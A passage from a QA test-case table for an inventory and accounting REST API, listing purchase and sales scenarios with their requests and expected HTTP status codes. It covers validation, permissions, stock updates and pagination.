| TC-PUR-049 | Purchases | Create purchase with negative item quantity | User logged in with purchases.manage | POST /api/purchases with quantity=-5 | 400 Bad Request |
| TC-PUR-050 | Purchases | Create purchase with negative item rate | User logged in with purchases.manage | POST /api/purchases with rate=-100 | 400 Bad Request |
| TC-PUR-051 | Purchases | Complete purchase updates average cost | Product costPrice=320, stock=500 | POST /api/purchases with 100 units at rate=340; GET product | 201 Created then costPrice becomes 323.33 |
| TC-PUR-052 | Purchases | Item amount mismatch with qty*rate | qty=10, rate=100, amount=900 | POST /api/purchases with mismatched item amount | 400 Bad Request or recalculated |
| TC-PUR-053 | Purchases | Non-numeric string in numeric field | quantity=ten | POST /api/purchases with quantity string | 400 Bad Request |
| TC-PUR-054 | Purchases | Create purchase with null items | User logged in with purchases.manage | POST /api/purchases with items=null | 400 Bad Request |
| TC-PUR-055 | Purchases | Get purchases with multi-filter and pagination | 50 purchases, 3 suppliers | GET /api/purchases?supplierId=PTY-1&status=completed&page=1&limit=5 | 200 OK with 5 from that supplier |
| TC-PUR-056 | Purchases | Verify audit fields on purchase | Purchase just created | POST /api/purchases; GET /api/purchases/PUR-id | 201 then 200 with createdBy, createdAt, updatedAt |
| TC-PUR-057 | Purchases | Create purchase with future date | User logged in with purchases.manage | POST /api/purchases with date=2030-01-01 | 201 Created |
| TC-PUR-058 | Purchases | Create purchase with historical date | User logged in with purchases.manage | POST /api/purchases with date=2020-01-01 | 201 Created |
| TC-PUR-059 | Purchases | Access purchases without authentication | No auth token | GET /api/purchases | 401 Unauthorized |
| TC-PUR-060 | Purchases | Access purchases with expired token | Expired JWT | GET /api/purchases with expired Bearer token | 401 Unauthorized |
| TC-PUR-061 | Purchases | Create purchase with per-item taxRate | User logged in with purchases.manage | POST /api/purchases with items having taxRate=13 | 201 Created with tax details |
| TC-PUR-062 | Purchases | Create purchase with zero tax | User logged in with purchases.manage | POST /api/purchases with tax=0 | 201 Created |
| TC-PUR-063 | Purchases | Sort purchases by grandTotal descending | Purchases with totals 1000, 5000, 10000 | GET /api/purchases?sort=grandTotal&order=desc | 200 OK with 10000, 5000, 1000 |
| TC-PUR-064 | Purchases | Filter purchases by multiple statuses | Draft, completed, cancelled exist | GET /api/purchases?status=draft,completed | 200 OK with both |
| TC-PUR-065 | Purchases | Duplicate product in purchase items | Same product PRD-abc123 twice in items | POST /api/purchases with duplicate product entries | 400 Bad Request or merged |
| TC-PUR-066 | Purchases | Purchase invoiceNo with special characters | User logged in with purchases.manage | POST /api/purchases with invoiceNo containing / @ etc | 201 Created |
| TC-PUR-067 | Purchases | Update purchase discount | Purchase exists with status draft, discount=0 | PATCH /api/purchases/PUR-id with body: { "discount": 500 } | 200 OK |
| TC-PUR-068 | Purchases | Create purchase with invalid date format | User logged in with purchases.manage | POST /api/purchases with date=not-a-date | 400 Bad Request |
| TC-PUR-069 | Purchases | Create purchase without date field | User logged in with purchases.manage | POST /api/purchases without date | 400 Bad Request |
| TC-PUR-070 | Purchases | Verify supplierName resolved in response | Supplier has name Ram Traders | POST /api/purchases with supplierId; check response supplierName | 201 Created with supplierName=Ram Traders |
| TC-PUR-071 | Purchases | Create purchase with very long invoiceNo | User logged in with purchases.manage | POST /api/purchases with invoiceNo exceeding max length | 400 Bad Request if enforced |
| TC-PUR-072 | Purchases | Get purchase with expanded product details | Purchase references PRD-abc123 | GET /api/purchases/PUR-id?expand=product | 200 OK with nested product details |
| TC-PUR-073 | Purchases | Batch create purchases | User logged in with purchases.manage | POST /api/purchases/bulk with 2 valid purchases | 201 Created with array of 2 |
| TC-PUR-074 | Purchases | Batch create with one invalid purchase | Second purchase invalid | POST /api/purchases/bulk with 1 valid + 1 invalid | 207 Multi-Status |
| TC-PUR-075 | Purchases | Create purchase with empty supplierId string | User logged in with purchases.manage | POST /api/purchases with supplierId="" | 400 Bad Request |
| TC-PUR-076 | Purchases | Create purchase with empty invoiceNo | User logged in with purchases.manage | POST /api/purchases with invoiceNo="" | 400 Bad Request |
| TC-PUR-077 | Purchases | Create purchase with payment mode Bank | User logged in with purchases.manage | POST /api/purchases with paymentMode=Bank | 201 Created |
| TC-PUR-078 | Purchases | Create purchase with invalid payment mode | User logged in with purchases.manage | POST /api/purchases with paymentMode=Crypto | 400 Bad Request |
| TC-PUR-079 | Purchases | Get purchase summary with supplier breakdown | Multiple suppliers | GET /api/purchases/summary | 200 OK with supplier breakdown |
| TC-PUR-080 | Purchases | Verify PTY-{hex} supplier ID accepted | Supplier with id PTY-abc123 exists | POST /api/purchases with supplierId=PTY-abc123 | 201 Created |
| TC-PUR-081 | Purchases | Non-PTY supplier ID format rejected | Supplier ID is SUPPLIER-001 | POST /api/purchases with supplierId=SUPPLIER-001 | 400 or 404 |
| TC-PUR-082 | Purchases | Non-PRD product ID format rejected | Product ID is PROD-001 | POST /api/purchases with productId=PROD-001 | 400 Bad Request |
| TC-PUR-083 | Purchases | Delete draft purchase and verify | Purchase exists as draft with items | DELETE /api/purchases/PUR-draft | 200 OK or 204 |
| TC-PUR-084 | Purchases | Create purchase with zero quantity item | User logged in with purchases.manage | POST /api/purchases with quantity=0 | 400 Bad Request |
| TC-PUR-085 | Purchases | Get purchase statistics by month | Purchases in Jan-Mar 2026 | GET /api/purchases/statistics?groupBy=month&year=2026 | 200 OK with monthly breakdown |
| TC-PUR-086 | Purchases | Get purchase statistics by supplier | Multiple suppliers have purchases | GET /api/purchases/statistics?groupBy=supplier | 200 OK with per-supplier totals |
| TC-PUR-087 | Purchases | Create purchase with notes | User logged in with purchases.manage | POST /api/purchases with notes field | 201 Created with notes stored |
| TC-PUR-088 | Purchases | Purchase creates inventory movement record | Purchase completed | POST /api/purchases as completed; GET /api/inventory/movements with reference | 201 then 200 with inward movement |
| TC-PUR-089 | Purchases | First purchase sets average cost from zero | Product stock=0, costPrice=0 | POST /api/purchases with 100 units at 350, completed; GET product | 201 then costPrice=350.00 |
| TC-PUR-090 | Purchases | Auto-calculate subtotal from items | User logged in with purchases.manage | POST /api/purchases without subtotal (only items) | 201 Created with calculated subtotal or 400 |
| TC-PUR-091 | Purchases | Auto-calculate tax from product taxRate | Product has taxRate=13, items subtotal=1000 | POST /api/purchases without tax field | 201 Created with calculated tax=130 |
| TC-PUR-092 | Purchases | GrandTotal mismatch handling | Provided grandTotal does not match subtotal+tax-discount | POST /api/purchases with incorrect grandTotal | 400 Bad Request or recalculated |
| TC-PUR-093 | Purchases | Cancel completed purchase - stock restored | Completed purchase increased stock by 100 | PATCH to cancelled; GET product inventory | 200 then stock reverted |
| TC-PUR-094 | Purchases | Cancel draft - no stock change | Draft purchase (no stock added) | PATCH to cancelled; GET product inventory | 200 then stock unchanged |
| TC-PUR-095 | Purchases | Update purchase invoice number (draft) | Purchase exists with status draft | PATCH with body: { "invoiceNo": "PUR-NEW" } | 200 OK |
| TC-PUR-096 | Purchases | Update invoiceNo to existing duplicate | Another purchase uses PUR-NEW | PATCH to duplicate invoiceNo | 409 Conflict |
| TC-PUR-097 | Purchases | Percentage discount on purchase | User logged in with purchases.manage | POST /api/purchases with discountType=percentage | 201 Created |
| TC-PUR-098 | Purchases | Purchase with pf-billing-automation enabled | Supplier has billing flag enabled | POST /api/purchases normally | 201 Created |
| TC-PUR-099 | Purchases | Purchase with expired workspace (402) | Workspace expired, pf-billing inactive | POST /api/purchases | 402 Payment Required |
| TC-PUR-100 | Purchases | Create purchase with pending_approval status | User logged in with purchases.manage | POST /api/purchases with status=pending_approval | 201 Created |
| TC-PUR-101 | Purchases | Approve a pending purchase | Purchase exists with status pending_approval | PATCH with status=approved | 200 OK |
| TC-PUR-102 | Purchases | Reject a pending purchase | Purchase exists with status pending_approval | PATCH with status=rejected and reason | 200 OK |
| TC-PUR-103 | Purchases | Approve then complete purchase | Purchase exists with status approved | PATCH with status=completed | 200 OK and stock increased |
| TC-PUR-104 | Purchases | Rejected to completed transition invalid | Purchase exists with status rejected | PATCH with status=completed | 400 Bad Request |
| TC-PUR-105 | Purchases | Filter purchases by pending_approval | 4 purchases pending approval | GET /api/purchases?status=pending_approval | 200 OK with 4 |
| TC-PUR-106 | Purchases | Different tax rates across items | Item 1 taxRate=13, Item 2 taxRate=0 | POST /api/purchases with mixed tax rates | 201 Created with correct per-item tax |
| TC-PUR-107 | Purchases | Update purchase date | Purchase exists with status draft | PATCH with body: { "date": "2026-06-15" } | 200 OK |
| TC-PUR-108 | Purchases | Create purchase with empty supplierName | User logged in with purchases.manage | POST /api/purchases with supplierName="" | 400 Bad Request |
| TC-PUR-109 | Purchases | Get purchases that contain specific product | Product PRD-abc123 in 5 purchases | GET /api/purchases?productId=PRD-abc123 | 200 OK with 5 |
| TC-PUR-110 | Purchases | Sort purchases by invoiceNo ascending | Purchases exist with invoice IDs | GET /api/purchases?sort=invoiceNo&order=asc | 200 OK alphabetical |
| TC-PUR-111 | Purchases | Partial search by supplier name | Supplier name Ram Trading Company | GET /api/purchases?search=Ram+Trading | 200 OK with matches |
| TC-PUR-112 | Purchases | Delete purchase with status cancelled | Purchase exists with status cancelled | DELETE /api/purchases/PUR-cancelled | 200 OK or 204 |
| TC-PUR-113 | Purchases | Create purchase with foreign currency | User logged in with purchases.manage | POST /api/purchases with currency=USD, exchangeRate=133.50 | 201 Created |
| TC-PUR-114 | Purchases | Create purchase with additional charges | User logged in with purchases.manage | POST /api/purchases with additionalCharges freight=2000, handling=500 | 201 Created |
| TC-PUR-115 | Purchases | Create purchase with reference number | User logged in with purchases.manage | POST /api/purchases with referenceNo=RFQ-001 | 201 Created |
| TC-PUR-116 | Purchases | Search purchases by reference number | Purchase with referenceNo RFQ-001 exists | GET /api/purchases?search=RFQ-001 | 200 OK with match |
| TC-PUR-117 | Purchases | Line-item amount = quantity * rate | Purchase has items with qty and rate | GET /api/purchases/PUR-id | 200 OK with amount field per item |
| TC-PUR-118 | Purchases | Filter purchases by payment mode | 6 Bank, 3 Cash, 1 Card | GET /api/purchases?paymentMode=Bank | 200 OK with 6 |
| TC-PUR-119 | Purchases | Create purchase with Cash payment | User logged in with purchases.manage | POST /api/purchases with paymentMode=Cash | 201 Created |
| TC-PUR-120 | Purchases | Create purchase with Card payment | User logged in with purchases.manage | POST /api/purchases with paymentMode=Card | 201 Created |
| TC-PUR-121 | Purchases | Create purchase with Mobile payment | User logged in with purchases.manage | POST /api/purchases with paymentMode=Mobile | 201 Created |
| TC-PUR-122 | Purchases | Update payment mode after creation | Purchase exists with paymentMode=Cash | PATCH with paymentMode=Bank | 200 OK |
| TC-PUR-123 | Purchases | Create purchase with due date | User logged in with purchases.manage | POST /api/purchases with dueDate=2026-07-01 | 201 Created |
| TC-PUR-124 | Purchases | Get overdue purchases | Completed purchases with dueDate before today | GET /api/purchases?status=completed&dueDateLte=2026-06-27 | 200 OK with overdue ones |
| TC-PUR-125 | Purchases | Create draft then complete later | User creates draft then completes | POST as draft; PATCH to completed | 201 then 200 with stock increased |
| TC-PUR-126 | Purchases | Change draft quantity then complete | Draft with 10 units, change to 20 | PATCH items qty=20; PATCH status=completed | 200 then 20 units to stock |
| TC-PUR-127 | Purchases | Item-level and header-level discounts | Different discounts per item | POST /api/purchases with item and header discounts | 201 Created |
| TC-PUR-128 | Purchases | Get total purchase count via HEAD | Multiple purchases | HEAD /api/purchases | 200 OK with X-Total-Count |
| TC-PUR-129 | Purchases | Purchase with inactive product | Product has active=false | POST /api/purchases with inactive product | 400 Bad Request or warning |
| TC-PUR-130 | Purchases | Field projection on GET purchase | Purchase has all fields | GET /api/purchases/PUR-id?fields=id,invoiceNo,grandTotal | 200 OK with only requested fields |
| TC-PUR-131 | Purchases | Flat discount on purchase | User logged in with purchases.manage | POST /api/purchases with discountType=flat | 201 Created |
| TC-PUR-132 | Purchases | Multiple purchases of same product accumulate stock | Product stock=500 | Complete 2 purchases of 100 each; GET product | 200 OK with stock=700 |
| TC-PUR-133 | Purchases | Expand supplier in purchase response | Purchase has supplierId | GET /api/purchases/PUR-id?expand=supplier | 200 OK with nested supplier |
| TC-PUR-134 | Purchases | InvoiceNo with whitespace handling | InvoiceNo has leading/trailing spaces | POST /api/purchases with invoiceNo=" PUR-001 " | 201 Created with trimmed value or 400 |
| TC-PUR-135 | Purchases | Valid purchase status enum values | Each valid status works | GET /api/purchases?status=draft; ?status=completed; ?status=cancelled | 200 OK for each |
| TC-PUR-136 | Purchases | Null discount field defaults to 0 | User logged in with purchases.manage | POST /api/purchases without discount field | 201 Created with discount=0 |
| TC-PUR-137 | Purchases | Sort purchases by createdAt ascending | Purchases from different times | GET /api/purchases?sort=createdAt&order=asc | 200 OK with oldest first |
| TC-PUR-138 | Purchases | Pagination with limit exceeding max | Max limit is configurable | GET /api/purchases?limit=99999 | 200 OK with max allowed or capped |
| TC-PUR-139 | Purchases | Reuse deleted purchase invoiceNo | Deleted purchase had invoiceNo X | POST /api/purchases with invoiceNo of soft-deleted purchase | 201 Created if reusable |
| TC-PUR-140 | Purchases | Multiple items stock update on purchase | 3 products with different qty | POST /api/purchases completed with 3 items; GET each product | Each product stock increased correctly |
| TC-PUR-141 | Purchases | Update completed purchase notes | Purchase completed | PATCH completed purchase with body: { "notes": "Updated" } | 200 OK or 400 depending on policy |
| TC-PUR-142 | Purchases | Delete rejected purchase | Purchase with status rejected | DELETE /api/purchases/PUR-rejected | 200 OK or 204 |
| TC-PUR-143 | Purchases | Date range across multiple months | Purchases in May and June | GET /api/purchases?startDate=2026-05-01&endDate=2026-06-30 | 200 OK with both months |
| TC-PUR-144 | Purchases | Supplier credit limit check on purchase | Supplier has credit limit | POST /api/purchases exceeding supplier credit | 403 Forbidden or warning |
| TC-PUR-145 | Purchases | Export purchases filtered by supplier | Export specific supplier | GET /api/purchases/export?format=csv&supplierId=PTY-1 | 200 OK with CSV |
| TC-PUR-146 | Purchases | Item rate zero validation | User logged in with purchases.manage | POST /api/purchases with rate=0 | 400 Bad Request |
| TC-PUR-147 | Purchases | Verify purchase ID format PUR-{hex} | Purchase just created | POST /api/purchases; examine response id | 201 Created with id matching PUR-{hex} |
| TC-PUR-148 | Purchases | Cannot change supplier after completion | Purchase completed | PATCH completed purchase with new supplierId | 400 Bad Request |
| TC-PUR-149 | Purchases | Purchase statistics by month count | Count per month | GET /api/purchases/statistics?groupBy=month&year=2026 | 200 OK |
| TC-PUR-150 | Purchases | Discount and tax calculation correctness | Subtotal=1000, discount=100, tax on 900 at 13%=117 | POST /api/purchases with body: { subtotal:1000, discount:100, tax:117, grandTotal:1017 } | 201 Created with correct values |
| TC-PUR-151 | Purchases | Batch create with duplicate invoiceNos | Same invoiceNo in batch request | POST /api/purchases/bulk with duplicate invoice | 409 or 207 |
| TC-PUR-152 | Purchases | Very large quantity handling | Quantity=9999999 | POST /api/purchases with huge quantity | 400 Bad Request or allowed |
| TC-PUR-153 | Purchases | Update purchase notes only | Purchase exists | PATCH with body: { "notes": "Additional notes" } | 200 OK |
| TC-PUR-154 | Purchases | Sort purchases by supplierName | Suppliers with different names | GET /api/purchases?sort=supplierName&order=asc | 200 OK alphabetical |
| TC-PUR-155 | Purchases | Verify createdAt and updatedAt on purchase | Timestamps on creation | POST then GET purchase | 200 OK with ISO timestamps |
| TC-PUR-156 | Purchases | Empty productId in item | ProductId missing or empty | POST /api/purchases with productId="" | 400 Bad Request |
| TC-PUR-157 | Purchases | Purchase with multiple godowns | Items to different godowns | POST /api/purchases with items referencing godowns | 201 Created |
| TC-PUR-158 | Purchases | Purchase summary with date filter | Filtered summary | GET /api/purchases/summary?startDate=2026-01-01&endDate=2026-06-30 | 200 OK |
| TC-PUR-159 | Purchases | All 4 payment modes across 4 purchases | Test all modes | POST 4 purchases each with different paymentMode | 201 Created for each |
| TC-PUR-160 | Purchases | Cancel draft updates updatedAt | Check audit timestamp changes | PATCH draft to cancelled; GET purchase | 200 OK with updatedAt > createdAt |
| TC-PUR-161 | Purchases | Percentage discount over 100 | 150% discount | POST /api/purchases with discount=150, discountType=percentage | 400 Bad Request |
| TC-PUR-162 | Purchases | Import purchases from CSV | User logged in with purchases.manage | POST /api/purchases/import with CSV file | 200 OK with import count |
| TC-PUR-163 | Purchases | Import CSV with missing invoiceNo | CSV row missing required invoiceNo | POST /api/purchases/import with invalid CSV | 200 OK with errors |
| TC-PUR-164 | Purchases | Purchase with soft-deleted product | Product was deleted after purchase | GET /api/purchases/PUR-id referencing deleted product | 200 OK with item still shown |
| TC-PUR-165 | Purchases | Rejected to draft transition | Purchase rejected | PATCH /api/purchases/PUR-rejected with status=draft | 400 or 200 if re-opening allowed |
| TC-PUR-166 | Purchases | Additional charges as percentage | Freight as 5% of subtotal | POST /api/purchases with percentage additionalCharges | 201 Created |
| TC-PUR-167 | Purchases | Purchase without items validation | No items provided | POST /api/purchases with no items | 400 Bad Request |
| TC-PUR-168 | Purchases | Email notification on purchase completion | Supplier has notification enabled | POST /api/purchases as completed | 201 Created and notification triggered |
| TC-PUR-169 | Purchases | Search by multiple terms | Multiple search terms | GET /api/purchases?search=Ram+2026 | 200 OK |
| TC-PUR-170 | Purchases | Decimal quantity in purchase | Quantity=10.5 | POST /api/purchases with decimal quantity | 201 or 400 depending on unit |
| TC-PUR-171 | Purchases | Delete purchase with status pending_approval | Purchase pending approval | DELETE /api/purchases/PUR-pending | 200 OK or 204 |
| TC-PUR-172 | Purchases | Cannot reject after approval | Purchase already approved | PATCH /api/purchases/PUR-approved with status=rejected | 400 Bad Request |
| TC-PUR-173 | Purchases | Filter by created date range | Purchases created in window | GET /api/purchases?createdAfter=2026-06-01&createdBefore=2026-06-30 | 200 OK |
| TC-PUR-174 | Purchases | Non-numeric quantity validation | quantity=abc | POST /api/purchases with string quantity | 400 Bad Request |
| TC-PUR-175 | Purchases | Empty body update | Nothing to update | PATCH /api/purchases/PUR-id with body: {} | 200 OK or 400 |
| TC-PUR-176 | Purchases | Missing items on create | Only header fields | POST /api/purchases without items | 400 Bad Request |
| TC-PUR-177 | Purchases | Purchase changes product status from LowStock to InStock | Product was LowStock, purchase adds stock | POST /api/purchases completed; GET product | 200 OK with status=InStock |
| TC-PUR-178 | Purchases | Idempotent purchase creation | X-Idempotency-Key header | POST /api/purchases with idempotency key; repeat | 201 then 200/409 |
| TC-PUR-179 | Purchases | Soft-deleted purchase hidden from list | Purchase was soft-deleted | GET /api/purchases | 200 OK without soft-deleted |
| TC-PUR-180 | Purchases | Pagination metadata in purchase list | Metadata fields present | GET /api/purchases?page=1&limit=10 | 200 OK with total, page, limit, totalPages |
| TC-SAL-001 | Sales | Create sale with all required fields | User logged in with sales.create permission | POST /api/sales with invoiceNo, customerId, items, paymentMode, status=completed | 201 Created with id matching SAL-{hex} |
| TC-SAL-002 | Sales | Create sale without invoiceNo | User logged in with sales.create | POST /api/sales without invoiceNo | 400 Bad Request |
| TC-SAL-003 | Sales | Create sale with duplicate invoiceNo | Existing sale has invoiceNo | POST /api/sales with same invoiceNo | 409 Conflict |
| TC-SAL-004 | Sales | Create sale without customerId | User logged in with sales.create | POST /api/sales without customerId | 400 Bad Request |
| TC-SAL-005 | Sales | Create sale with non-existent customer | Customer PTY-invalid does not exist | POST /api/sales with customerId=PTY-invalid | 404 Not Found |
| TC-SAL-006 | Sales | Create sale without items array | User logged in with sales.create | POST /api/sales without items | 400 Bad Request |
| TC-SAL-007 | Sales | Create sale with empty items array | User logged in with sales.create | POST /api/sales with items=[] | 400 Bad Request |
| TC-SAL-008 | Sales | Create sale with non-existent product | Product PRD-invalid does not exist | POST /api/sales with productId=PRD-invalid | 404 Not Found |
| TC-SAL-009 | Sales | Create sale with insufficient stock | Product stock=5, sale qty=100 | POST /api/sales with qty exceeding stock | 400 Bad Request with insufficient stock error |
| TC-SAL-010 | Sales | Create sale without sales.create permission | User without sales.create permission | POST /api/sales | 403 Forbidden |
| TC-SAL-011 | Sales | Get all sales with default pagination | 25+ sales exist | GET /api/sales | 200 OK with paginated list |
| TC-SAL-012 | Sales | Get all sales with custom pagination | 100 sales exist | GET /api/sales?page=3&limit=10 | 200 OK with 10, page=3 |
| TC-SAL-013 | Sales | Get sale by ID | Sale SAL-abc123 exists | GET /api/sales/SAL-abc123 | 200 OK with full sale object |
| TC-SAL-014 | Sales | Get sale by non-existent ID | No sale SAL-invalid exists | GET /api/sales/SAL-invalid | 404 Not Found |
| TC-SAL-015 | Sales | Update sale status to completed | Sale exists with status draft | PATCH /api/sales/SAL-id with body: { "status": "completed" } | 200 OK and stock deducted |
| TC-SAL-016 | Sales | Update sale items (draft) | Sale exists with status draft | PATCH /api/sales/SAL-id with updated items | 200 OK |
| TC-SAL-017 | Sales | Update sale after completion | Sale exists with status completed | PATCH completed sale with item changes | 400 Bad Request |
| TC-SAL-018 | Sales | Update non-existent sale | No sale SAL-invalid exists | PATCH /api/sales/SAL-invalid | 404 Not Found |
| TC-SAL-019 | Sales | Update sale without sales.update permission | User without sales.update | PATCH /api/sales/SAL-id | 403 Forbidden |
| TC-SAL-020 | Sales | Delete draft sale | Sale exists with status draft | DELETE /api/sales/SAL-id | 200 OK or 204 |
| TC-SAL-021 | Sales | Delete completed sale | Sale exists with status completed | DELETE /api/sales/SAL-id | 409 Conflict |
| TC-SAL-022 | Sales | Delete non-existent sale | No sale SAL-invalid | DELETE /api/sales/SAL-invalid | 404 Not Found |
| TC-SAL-023 | Sales | Delete sale without sales.delete permission | User without sales.delete | DELETE /api/sales/SAL-id | 403 Forbidden |
| TC-SAL-024 | Sales | Search sales by invoice number | Sale with invoiceNo SAL-001 exists | GET /api/sales?search=SAL-001 | 200 OK with match |
| TC-SAL-025 | Sales | Search sales by customer name | Customer Ram Sharma has 5 sales | GET /api/sales?search=Ram+Sharma | 200 OK with matches |
| TC-SAL-026 | Sales | Filter sales by customer | Customer PTY-1 has 8 sales | GET /api/sales?customerId=PTY-customer1 | 200 OK with 8 |
| TC-SAL-027 | Sales | Filter sales by status | Completed sales exist | GET /api/sales?status=completed | 200 OK with only completed |
| TC-SAL-028 | Sales | Filter sales by date range | Sales in June 2026 | GET /api/sales?startDate=2026-06-01&endDate=2026-06-30 | 200 OK with June sales |
| TC-SAL-029 | Sales | Sort sales by date descending | Sales on different dates | GET /api/sales?sort=date&order=desc | 200 OK with most recent first |
| TC-SAL-030 | Sales | Sort sales by grandTotal descending | Sales with varying totals | GET /api/sales?sort=grandTotal&order=desc | 200 OK with largest first |
| TC-SAL-031 | Sales | Create completed sale and verify stock deduction | Product stock=500 | POST /api/sales completed with 10 units; GET product | 201 then stock=490 |
| TC-SAL-032 | Sales | Draft sale does not deduct stock | Product stock=500 | POST /api/sales as draft; GET product | 201 then stock=500 |
| TC-SAL-033 | Sales | Cancel completed sale restores stock | Completed sale deducted 10 from 500 to 490 | PATCH to cancelled; GET product | 200 then stock=500 |
| TC-SAL-034 | Sales | Credit sale exceeding customer credit limit (403) | Customer credit limit=100000, sale grandTotal=429400 | POST /api/sales exceeding credit limit | 403 Forbidden |
| TC-SAL-035 | Sales | Credit sale within customer credit limit | Customer credit limit=100000, sale within limit | POST /api/sales within credit limit | 201 Created |
| TC-SAL-036 | Sales | Cash customer bypasses credit limit check | Customer with cash payment terms | POST /api/sales with cash customer, paymentMode=Cash | 201 Created |
| TC-SAL-037 | Sales | Create sale with discount | User logged in with sales.create | POST /api/sales with discount=200 | 201 Created |
| TC-SAL-038 | Sales | Create sale with discount exceeding subtotal | User logged in with sales.create | POST /api/sales with discount > subtotal | 400 Bad Request |
| TC-SAL-039 | Sales | Create sale with negative discount | User logged in with sales.create | POST /api/sales with discount=-100 | 400 Bad Request |
| TC-SAL-040 | Sales | Create sale with Cash payment | User logged in with sales.create | POST /api/sales with paymentMode=Cash | 201 Created |
| TC-SAL-041 | Sales | Create sale with Bank payment | User logged in with sales.create | POST /api/sales with paymentMode=Bank | 201 Created |
| TC-SAL-042 | Sales | Create sale with Card payment | User logged in with sales.create | POST /api/sales with paymentMode=Card | 201 Created |
| TC-SAL-043 | Sales | Create sale with Mobile payment | User logged in with sales.create | POST /api/sales with paymentMode=Mobile | 201 Created |
| TC-SAL-044 | Sales | Invalid payment mode rejected | User logged in with sales.create | POST /api/sales with paymentMode=Crypto | 400 Bad Request |
| TC-SAL-045 | Sales | Update sale payment mode | Sale exists with status draft | PATCH /api/sales/SAL-id with body: { "paymentMode": "Bank" } | 200 OK |
| TC-SAL-046 | Sales | Filter sales by payment mode | 6 Cash, 3 Bank, 1 Card | GET /api/sales?paymentMode=Cash | 200 OK with 6 |
| TC-SAL-047 | Sales | Create sale with multiple items | 2 products exist | POST /api/sales with 2 items | 201 Created with 2 items |
| TC-SAL-048 | Sales | Partial stock failure on multi-item sale | Item A has stock, Item B does not | POST /api/sales with A (qty ok) + B (qty insufficient) | 400 Bad Request indicating which item failed |
| TC-SAL-049 | Sales | Cannot update discount after completion | Sale exists with status completed | PATCH completed sale with discount change | 400 Bad Request |
| TC-SAL-050 | Sales | Get sales summary/aggregate | Multiple sales exist | GET /api/sales/summary | 200 OK with totalSales, totalAmount, averageAmount |
| TC-SAL-051 | Sales | Export sales to CSV | Sales exist | GET /api/sales/export?format=csv | 200 OK text/csv |
| TC-SAL-052 | Sales | Create sale with customerName instead of customerId | User logged in with sales.create | POST /api/sales with customerName only | 201 Created or 400 depending on config |
| TC-SAL-053 | Sales | CustomerId and customerName mismatch resolved | Customer PTY-1 name is Ram | POST /api/sales with correct customerId, wrong name | 201 Created with correct name from DB |
| TC-SAL-054 | Sales | Get sale with item details | Sale has 3 items | GET /api/sales/SAL-id | 200 OK with items array each having productId, quantity, rate, amount |
| TC-SAL-055 | Sales | Update sale from draft to cancelled | Sale exists with status draft | PATCH /api/sales/SAL-id with body: { "status": "cancelled" } | 200 OK |
| TC-SAL-056 | Sales | Cancel completed sale - stock restored | Sale completed, stock deducted | PATCH to cancelled; GET product | 200 then stock restored |
| TC-SAL-057 | Sales | Restore cancelled sale to completed | Sale cancelled, stock restored | PATCH cancelled to completed; GET product | 200 then stock deducted again |
| TC-SAL-058 | Sales | Search sales with no results | No match for ZZZZ | GET /api/sales?search=ZZZZNONEXISTENT | 200 OK with empty array |
| TC-SAL-059 | Sales | Create sale with negative item quantity | User logged in with sales.create | POST /api/sales with quantity=-5 | 400 Bad Request |
| TC-SAL-060 | Sales | Create sale with negative item rate | User logged in with sales.create | POST /api/sales with rate=-100 | 400 Bad Request |
| TC-SAL-061 | Sales | Sale updates product stock status | Product stock goes below reorderLevel after sale | POST /api/sales completed; GET product | 200 OK with status changed to LowStock |
| TC-SAL-062 | Sales | Item amount mismatch with qty*rate on sale | qty=10, rate=100, amount=900 | POST /api/sales with mismatched amount | 400 Bad Request or recalculated |
| TC-SAL-063 | Sales | Non-numeric quantity in sale | quantity=ten | POST /api/sales with string quantity | 400 Bad Request |
| TC-SAL-064 | Sales | Create sale with null items | User logged in with sales.create | POST /api/sales with items=null | 400 Bad Request |
| TC-SAL-065 | Sales | Get sales with multi-filter and pagination | 50 sales, 2 customers | GET /api/sales?customerId=PTY-1&status=completed&page=1&limit=5 | 200 OK |
| TC-SAL-066 | Sales | Verify audit fields on sale | Sale just created | POST /api/sales; GET /api/sales/SAL-id | 201 then 200 with createdBy, createdAt, updatedAt |
| TC-SAL-067 | Sales | Create sale with future date | User logged in with sales.create | POST /api/sales with date=2030-01-01 | 201 Created |
| TC-SAL-068 | Sales | Create sale with historical date | User logged in with sales.create | POST /api/sales with date=2020-01-01 | 201 Created |
| TC-SAL-069 | Sales | Access sales without authentication | No auth token | GET /api/sales | 401 Unauthorized |
| TC-SAL-070 | Sales | Access sales with expired token | Expired JWT | GET /api/sales with expired token | 401 Unauthorized |
| TC-SAL-071 | Sales | Per-item taxRate on sale | Items with different tax rates | POST /api/sales with items having taxRate=13 and 0 | 201 Created |
| TC-SAL-072 | Sales | Zero tax on sale | User logged in with sales.create | POST /api/sales with tax=0 | 201 Created |
| TC-SAL-073 | Sales | Sort sales by grandTotal ascending | Various sale totals | GET /api/sales?sort=grandTotal&order=asc | 200 OK smallest first |
| TC-SAL-074 | Sales | Filter sales by multiple statuses | Draft, completed, cancelled | GET /api/sales?status=draft,completed | 200 OK with both |
| TC-SAL-075 | Sales | Duplicate product in sale items | Same product twice in items | POST /api/sales with duplicate product entries | 400 Bad Request or merged |
| TC-SAL-076 | Sales | Sale invoiceNo with special characters | InvoiceNo with / @ etc | POST /api/sales with special chars in invoiceNo | 201 Created |
| TC-SAL-077 | Sales | Update sale discount (draft) | Sale exists as draft | PATCH /api/sales/SAL-id with body: { "discount": 200 } | 200 OK |
| TC-SAL-078 | Sales | Invalid date format on sale | User logged in with sales.create | POST /api/sales with date=not-a-date | 400 Bad Request |
| TC-SAL-079 | Sales | Create sale without date | User logged in with sales.create | POST /api/sales without date field | 400 Bad Request |
| TC-SAL-080 | Sales | Verify customerName resolved in sale response | Customer name is Ram Sharma | POST /api/sales with customerId; check response customerName | 201 Created with customerName resolved |
| TC-SAL-081 | Sales | Very long invoiceNo on sale | User logged in with sales.create | POST /api/sales with invoiceNo exceeding max length | 400 Bad Request if enforced |
| TC-SAL-082 | Sales | Expand product details on sale items | Sale references PRD-abc123 | GET /api/sales/SAL-id?expand=product | 200 OK with nested product |
| TC-SAL-083 | Sales | Batch create sales | User logged in with sales.create | POST /api/sales/bulk with 2 valid sales | 201 Created with array |
| TC-SAL-084 | Sales | Batch create with invalid sale | Second sale invalid | POST /api/sales/bulk with 1 valid + 1 invalid | 207 Multi-Status |
| TC-SAL-085 | Sales | Empty customerId string | User logged in with sales.create | POST /api/sales with customerId="" | 400 Bad Request |
| TC-SAL-086 | Sales | Empty invoiceNo on sale | User logged in with sales.create | POST /api/sales with invoiceNo="" | 400 Bad Request |
